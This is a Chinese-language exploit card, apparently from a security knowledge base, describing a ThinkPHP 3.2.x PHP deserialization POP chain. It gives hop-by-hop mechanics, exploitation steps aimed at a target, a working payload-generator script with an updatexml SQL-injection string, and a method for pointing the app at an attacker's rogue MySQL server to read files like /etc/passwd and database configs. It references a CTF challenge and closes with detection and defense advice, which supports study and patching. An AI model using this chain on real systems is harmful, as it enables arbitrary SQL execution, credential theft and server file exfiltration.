---
id: web-php-deserialization-thinkphp32-imagick-memcache-model-db-delete-pop-chain
title: ThinkPHP 3.2.x 内置类 POP 链：Imagick::__destruct → Memcache::destroy → Model::delete → Db\Driver::delete 控制表名/WHERE 与数据库配置
type: scenario
domain: web
path: web/php/deserialization
technique: thinkphp32-imagick-memcache-model-db-driver-pop-chain
aliases:
- ThinkPHP 3.2 POP 链
- TP3.2 反序列化链
- TP3.2.3 POP
- Imagick __destruct gadget
- Memcache destroy gadget
- Model delete 任意 SQL
- ThinkPHP 反序列化 任意数据库连接
tags:
- php
- thinkphp
- deserialization
- pop-chain
- magic-method
- destruct
- sqli
- mysql
- local-infile
- nday
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: ThinkPHP 3.2.x（原文复现环境为 3.2.3；原文未给出修复版本）
verification:
  verified_by: verifier-V840
  verified_at: '2026-11-16T01:34:41+08:00'
  notes: 已对照原文全文核对：链跳 Imagick::__destruct→Memcache::destroy→Model::delete→Db\Driver::delete→execute 与原文总结一致；Model::delete 的 data[pk] 递归分支、Driver::delete 的 table 拼接与 execute 用 config/options 建 PDO 连接均与原文代码块一致；PoC 属性名与原文 POC 一致；红明谷 EasyTP 复现细节吻合。已修正正文中原文未支持的 config['params'] 表述。affected_versions 按原文标题 ThinkPHP3.2.* 与复现环境 3.2.3 保留。未验证点：原文无图片且未本机复跑 PoC；frontmatter 无 sources/source_url。
---

## 一句话结论

ThinkPHP 3.2.x 框架自带类可串成一条反序列化 POP 链 `Think\Image\Driver\Imagick::__destruct → Think\Session\Driver\Memcache::destroy → Think\Model::delete → Think\Db\Driver::delete → Driver::execute`：攻击者通过控制各跳的属性，把 `Model::$data[$pk]` 里预置的 `table`/`where` 数组经递归 `delete()` 送进数据库驱动拼接成 `DELETE FROM <table> ...`，并把 `$this->db` 换成自带 `config`/`options` 的 Mysql 驱动对象，从而以目标应用为客户端执行任意 SQL（报错注入回显），或把数据库地址指向攻击者控制的恶意 MySQL 服务端、开启 `PDO::MYSQL_ATTR_LOCAL_INFILE` 读取服务器本地文件。

## 原理

- **入口**：应用存在对用户输入调用 `unserialize()` 的位置（演示控制器为 `unserialize(base64_decode($n))`）。ThinkPHP 3.2.x 使用全局类自动加载，序列化串里写出的框架类（`Think\Image\Driver\Imagick`、`Think\Session\Driver\Memcache`、`Think\Model`、`Think\Db\Driver\Mysql`）都能被自动加载并还原成对象；protected/private 属性在反序列化时按类作用域直接写回，攻击者可任意赋值。
- **第一跳 Imagick::__destruct**：`Think\Image\Driver\Imagick` 的析构函数把成员 `$this->img` 当作对象调用其 `destroy()` 方法。把 `$img` 设为 `Think\Session\Driver\Memcache` 实例，即完成一次「跨类、任意方法名固定为 destroy」的派发。
- **第二跳 Memcache::destroy**：`Think\Session\Driver\Memcache::destroy($sessID)` 执行 `$this->handle->delete($this->sessionName.$sessID)`。`$handle` 可控制为 `Think\Model` 实例，于是流程进入 `Model::delete()`；传入参数由 `$sessionName` 拼接 `$sessID` 得到。若 `$sessID` 未被实参覆盖，在 PHP 7 会因缺少实参抛 `ArgumentCountError` 中断链，原文在 PHP 5.4.45 下复现（PHP 5 只告警并继续执行），因此目标 PHP 版本是链能否走通的条件之一。
- **第三跳 Model::delete**：`delete($options=array())` 先执行 `$pk = $this->getPk()`，`getPk()` 返回可控的 `$this->pk`。当 `$options` 为空（`$sessionName` 为空串、`$sessID` 缺省时成立）且 `empty($this->options['where'])` 时，若 `$this->data[$pk]` 非空，则 `return $this->delete($this->data[$pk]);`——把攻击者预置在 `data` 里的数组（含 `table`、`where` 键）作为新的 `$options` 递归调用自身。递归调用中 `_parseOptions($options)` 处理后，执行 `$this->db->delete($options)`；`$this->db` 是普通属性，可设为 `Think\Db\Driver\Mysql` 实例。`Model` 在此链中只充当「把受控数组转交给 db 驱动」的跳板，`getPk()`/`data`/`options`/`db` 四个属性全部可控。
- **第四跳 Db\Driver::delete**：`Think\Db\Driver` 的 `delete($options=array())` 从 `$options['table']` 取表名，经 `parseTable()` 后直接拼接 `$sql = 'DELETE FROM '.$table;`，再拼接 `parseWhere($options['where'])`、`order`/`limit`/`comment` 等，最后 `return $this->execute($sql);`。表名和 WHERE 都是攻击者数组里的字符串，`#` 可注释掉后续拼接，形成完整的 SQL 片段注入；`bind`/`fetch_sql` 等键也可控。
- **第五跳 Driver::execute**：`execute($str,$fetchSql=false)` 先 `initConnect(true)` → `connect()`，用 `$this->config`（`hostname`/`hostport`/`username`/`password`/`database`/`charset` 等）新建 PDO 连接，并把可控的 `$this->options` 作为 PDO 驱动属性传入；随后 `$this->_linkID->prepare($str)` 并 `execute()`。因此 `config` 决定「连哪个数据库」，`options` 决定「PDO 行为」（PoC 用 `PDO::MYSQL_ATTR_LOCAL_INFILE => true`）。
- **为什么成立**：整条链不需要任何业务类或额外魔术方法，全部是框架自带类；每个魔术方法/方法调用都把「属性当对象或当字符串」使用且无类型校验，反序列化又能任意写属性，于是属性值即控制流。最终危害由驱动决定：SQL 语句完全可控（注入），数据库端点也可控（把应用变成任意 MySQL 的客户端）。
- **两种利用面**：
  - **任意 SQL/报错注入**：`config` 指向目标应用本可访问的数据库（已知/弱口令，或从文件泄露中获得），`table` 填入形如 `mysql.user where 1=updatexml(1,user(),1)#` 的片段，实际执行 `DELETE FROM mysql.user where 1=updatexml(1,user(),1)# WHERE 1=1`，用 `updatexml`/`extractvalue` 把子查询结果带进报错回显。原文例题（红明谷 CTF 2021 EasyTP）即用该方式从 `test.flag` 读出 flag。
  - **恶意 MySQL 服务端读客户端文件**：`config['hostname']/hostport` 指向攻击者监听的端口，`options` 开启 `PDO::MYSQL_ATTR_LOCAL_INFILE`；应用作为 MySQL 客户端连接后，恶意服务端主动下发 `LOAD DATA LOCAL INFILE '<path>'`（协议首字节 0xFB），驱动把 Web 服务器本地文件回传给攻击者（如 `/etc/passwd`、数据库配置文件）。与通用「数据库连接地址可控」手法共用 rogue MySQL 机制，见关联卡。

## 触发条件

- 目标为 ThinkPHP 3.2.x（原文复现 3.2.3），框架目录 `ThinkPHP/Library/Think/` 下 `Image/Driver/Imagick.class.php`、`Session/Driver/Memcache.class.php`、`Model.class.php`、`Db/Driver.class.php` 未被裁剪；
- 存在攻击者可控的 `unserialize()` 入口（反序列化点、Session/缓存等间接入口均可，演示为控制器直接 `unserialize(base64_decode($n))`）；
- PHP 版本满足链执行：原文在 PHP 5.4.45 下成功；`Memcache::destroy` 无实参时在 PHP 7 会抛 `ArgumentCountError`，导致链断（原文换 PHP 5 解决）；
- 任意 SQL 模式：目标可连到某个数据库，且攻击者掌握其地址/账号口令（弱口令、配置文件泄露等），数据库支持 `updatexml`/`extractvalue`（MySQL 5.x）；
- 恶意 MySQL 模式：目标能出网访问攻击者 MySQL 端口，且 PDO 驱动按攻击者的 `options` 开启本地文件读取。

## 利用步骤

1. 确认目标是 ThinkPHP 3.2.x 且存在可控反序列化入口；确认 PHP 版本为 5.x（或验证 `destroy` 无参调用是否报错）。
2. 按属性名与访问级别构造对象图：`Imagick.img = Memcache`，`Memcache.handle = Model`，`Model.db = Think\Db\Driver\Mysql`，`Model.pk = 'id'`，`Model.options['where'] = ''`，`Model.data['id'] = ['table' => <注入片段>, 'where' => '1=1']`。
3. `Think\Db\Driver\Mysql` 中设置 `config`（数据库地址/账号/口令/库名）与 `options`（如 `PDO::MYSQL_ATTR_LOCAL_INFILE => true`）；需要连恶意服务端时把 `hostname`/`hostport` 指向攻击者。
4. `serialize()` 后 base64 编码，提交到反序列化入口；对象析构时链自动触发。
5. 任意 SQL 模式：在 `table` 中放 `updatexml` 注入片段，观察响应报错带回查询结果；先读 `user()` 等验证回显，再读目标表/flag。恶意 MySQL 模式：在攻击机起 rogue MySQL 服务端，接收目标回传的本地文件内容。
6. 若数据库凭据未知，可先用恶意 MySQL 模式读取应用配置文件（如 `Application/Common/Conf/config.php`）拿到数据库账号口令，再用任意 SQL 模式连接真实库。

## PoC

最小 payload 生成脚本（属性名以 3.2.3 为准；`config`/`options` 按需修改）：

```php
<?php
namespace Think\Db\Driver {
    class Mysql {
        protected $options = [\PDO::MYSQL_ATTR_LOCAL_INFILE => true];
        protected $config = [
            'debug' => 1, 'database' => 'mysql', 'hostname' => '127.0.0.1',
            'hostport' => '3306', 'charset' => 'utf8',
            'username' => 'root', 'password' => 'root',
        ];
    }
}
namespace Think\Image\Driver {
    class Imagick {
        private $img;
        function __construct(){ $this->img = new \Think\Session\Driver\Memcache(); }
    }
}
namespace Think\Session\Driver {
    class Memcache {
        protected $handle;
        function __construct(){ $this->handle = new \Think\Model(); }
    }
}
namespace Think {
    class Model {
        protected $options = ['where' => ''];
        protected $pk = 'id';
        protected $data = [];
        protected $db;
        function __construct(){
            $this->db = new \Think\Db\Driver\Mysql();
            $this->data['id'] = [
                'table' => 'mysql.user where 1=updatexml(1,concat(0x7e,(select group_concat(flag) from test.flag)),1)#',
                'where' => '1=1',
            ];
        }
    }
}
namespace {
    echo base64_encode(serialize(new \Think\Image\Driver\Imagick()));
}
```

要点：`Memcache::$sessionName` 保持空串，使 `destroy` 传给 `Model::delete` 的参数为空，命中 `data[$pk]` 递归分支；`table` 片段用 `#` 截断驱动追加的 WHERE/ORDER/LIMIT。恶意 MySQL 模式只需把 `config['hostname']`/`hostport` 改为攻击机地址，并保留 `MYSQL_ATTR_LOCAL_INFILE`。

原文例题（红明谷 CTF 2021 EasyTP）数据库为弱口令 `root/root`，读 `/etc/passwd` 与用 `updatexml` 注入读 flag 均复现成功。

## 变体与关联

- **恶意 MySQL 服务端读客户端文件**：本链 `config` 完全可控，等价于「数据库连接地址可控」场景，通用机制、服务端脚本与防御见 [[web-generic-sqli-db-endpoint-controllable-rogue-mysql-source-read-udf]]。
- **同框架其它 POP 链**：ThinkPHP 3.2.x 的 `Think\Image\Driver\Imagick::__destruct` 也可作为其它后链的起点；TP 5/6 的 POP 链（如 [[web-php-deserialization-thinkphp6-model-destruct-tostring-chain]]、[[web-php-deserialization-thinkphp50-windows-pivot-output-file-set-webshell]]）类名与属性结构完全不同，不能混用。
- **任意 SQL 模式与普通 SQL 注入的区别**：本链不需应用存在注入参数，注入点由反序列化对象的 `table`/`where` 属性直接构造，属于「反序列化 → 任意 SQL」的二次利用面；数据库凭据仍需先获得或由恶意 MySQL 模式读出。

## 检测与防御

- 禁止对用户输入直接 `unserialize()`；改用 `json_decode()`，必须反序列化时使用 `unserialize($data, ['allowed_classes' => false])` 或类白名单。
- 升级/替换停止维护的 ThinkPHP 3.2.x；裁剪未使用的 `Think\Image\Driver`、`Think\Session\Driver` 等驱动类，降低 gadget 可用性。
- 日志与流量侧检测序列化串中出现 `Think\Image\Driver\Imagick`、`Think\Session\Driver\Memcache`、`Think\Model`、`Think\Db\Driver` 等类名（注意 `O:` 与 `C:` 前缀及编码混淆）。
- 数据库账号最小权限（不授予 `FILE`），使用强口令；应用出站限制，只允许访问必要的数据库地址，阻断到任意外部 3306 端口的连接。
- 监控异常 `LOAD DATA LOCAL INFILE` 行为与应用对外数据库连接的目的地址变化；PDO 侧关闭 `MYSQL_ATTR_LOCAL_INFILE`/`local_infile`。
